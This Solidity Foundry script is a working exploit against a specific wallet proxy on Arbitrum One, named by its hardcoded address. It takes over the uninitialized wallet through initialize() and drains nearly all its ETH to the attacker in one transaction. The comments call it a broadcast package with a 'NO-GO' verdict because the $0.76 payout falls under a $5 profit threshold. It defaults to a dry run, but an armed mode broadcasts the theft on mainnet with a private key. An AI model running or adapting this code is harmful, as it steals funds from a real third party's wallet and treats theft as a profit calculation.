// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

interface Vm {
    function envOr(string calldata name, uint256 defaultValue) external returns (uint256);
    function envOr(string calldata name, string calldata defaultValue) external returns (string memory);
    function addr(uint256 privateKey) external returns (address);
    function deal(address account, uint256 newBalance) external;
    function etch(address target, bytes calldata code) external;
    function load(address target, bytes32 slot) external view returns (bytes32);
    function sign(uint256 privateKey, bytes32 digest) external returns (uint8 v, bytes32 r, bytes32 s);
    function startBroadcast(uint256 privateKey) external;
    function startBroadcast(address signer) external;
    function stopBroadcast() external;
}

interface IPerpieWallet {
    struct Transaction {
        address to;
        bytes callData;
        uint256 value;
        uint256 nonce;
    }
    function owner() external view returns (address);
    function nonce() external view returns (uint256);
    function initialize(address owner) external;
    function executeTransactions(Transaction[] calldata transactions, bytes[] calldata signatures) external;
}

/// Helper that performs takeover + drain in ONE transaction, removing the owner race between
/// initialize() and executeTransactions(). tx.origin is the EOA attacker, so the wallet's
/// gasless refund still goes to the attacker.
contract PerpieAtomic {
    function run(address wallet, address owner, uint256 value, uint256 nonce, bytes calldata sig) external {
        IPerpieWallet(wallet).initialize(owner);
        IPerpieWallet.Transaction[] memory txs = new IPerpieWallet.Transaction[](1);
        txs[0] = IPerpieWallet.Transaction({to: owner, callData: "", value: value, nonce: nonce});
        bytes[] memory sigs = new bytes[](1);
        sigs[0] = sig;
        IPerpieWallet(wallet).executeTransactions(txs, sigs);
    }
}

/// EX-226 broadcast package (NO-GO: gross $0.76 < $5 threshold).
/// Dry-run by default: without CONFIRM_BROADCAST + PRIVATE_KEY it simulates the exploit on a fork
/// using an ephemeral in-memory key and sends nothing. Real broadcast requires CONFIRM_BROADCAST=
/// YES_I_UNDERSTAND_EX226_NO_GO, PRIVATE_KEY and the --broadcast flag from run.sh/submit.sh.
contract PerpieAtomicDrain {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    address constant LOG = 0x000000000000000000636F6e736F6c652e6c6f67;

    address constant WALLET = 0x4D2D89B3Cd32CA55E133e739b7435886afDc2e93;
    address constant IMPL = 0xE162acce45F3f0aEd6Fee337dA6159900dfF5A07;
    bytes32 constant IMPL_SLOT = 0x360894a13ba1a3210667c828492db98dca3e2076cc3735a920a3ca505d382bbc;
    bytes32 constant WALLET_CODEHASH = 0x20ac2e7d15c7721a0e0c188f427a583da7c76bc7300630edbdb5cbf44a9506df;
    bytes32 constant CONFIRM_HASH = keccak256("YES_I_UNDERSTAND_EX226_NO_GO");
    uint256 constant EXPECTED_NONCE = 1;
    uint256 constant MIN_BALANCE = 400_000_000_000_000;
    uint256 constant BUFFER = 50_000_000_000_000;

    function _log(string memory s) internal view {
        (bool ok, ) = LOG.staticcall(abi.encodeWithSignature("log(string)", s));
        ok;
    }

    function run() external {
        require(block.chainid == 42161, "ABORT: wrong chain id (want Arbitrum One 42161)");
        string memory rpcUrl = vm.envOr("RPC_URL", string(""));
        require(bytes(rpcUrl).length > 0, "ABORT: RPC_URL env required");
        require(WALLET.codehash == WALLET_CODEHASH, "ABORT: wallet proxy codehash changed");
        require(address(uint160(uint256(vm.load(WALLET, IMPL_SLOT)))) == IMPL, "ABORT: impl slot changed");
        require(IPerpieWallet(WALLET).nonce() == EXPECTED_NONCE, "ABORT: wallet nonce changed");
        uint256 bal = WALLET.balance;
        require(bal >= MIN_BALANCE, "ABORT: wallet balance below minimum / already drained");

        string memory confirm = vm.envOr("CONFIRM_BROADCAST", string(""));
        uint256 envPk = vm.envOr("PRIVATE_KEY", uint256(0));
        bool armed = keccak256(bytes(confirm)) == CONFIRM_HASH && envPk != 0;
        uint256 pk = armed ? envPk : uint256(keccak256("EX226_DRY_RUN_EPHEMERAL_ONLY"));
        address attacker = vm.addr(pk);
        require(attacker != IPerpieWallet(WALLET).owner(), "ABORT: attacker is already owner");

        uint256 value = bal - BUFFER;
        bytes32 digest = keccak256(abi.encodePacked(attacker, bytes(""), value, EXPECTED_NONCE));
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        // Arbitrum L1-gas precompile 0x6C is not modeled by revm; stub it to return 0 in local script EVM only.
        // Cheatcode etch never broadcasts; on real Arbitrum the real precompile returns the L1 fee.
        vm.etch(address(0x6C), hex"60206000f3");
        if (!armed) {
            vm.deal(attacker, 1 ether);
            _log("DRY_RUN: preflights OK; simulating atomic initialize+executeTransactions on fork (no broadcast). VERDICT NO-GO.");
        } else {
            _log("ARMED: broadcasting atomic Perpie takeover+drain (NO-GO; residual dust only).");
        }

        vm.startBroadcast(pk);
        PerpieAtomic helper = new PerpieAtomic();
        helper.run(WALLET, attacker, value, EXPECTED_NONCE, sig);
        vm.stopBroadcast();

        require(IPerpieWallet(WALLET).owner() == attacker, "post: owner not attacker");
        require(WALLET.balance < BUFFER + 5_000_000_000_000, "post: wallet not drained");
        _log("DONE: owner taken and residual ETH sent to attacker (verify on explorer).");
    }
}
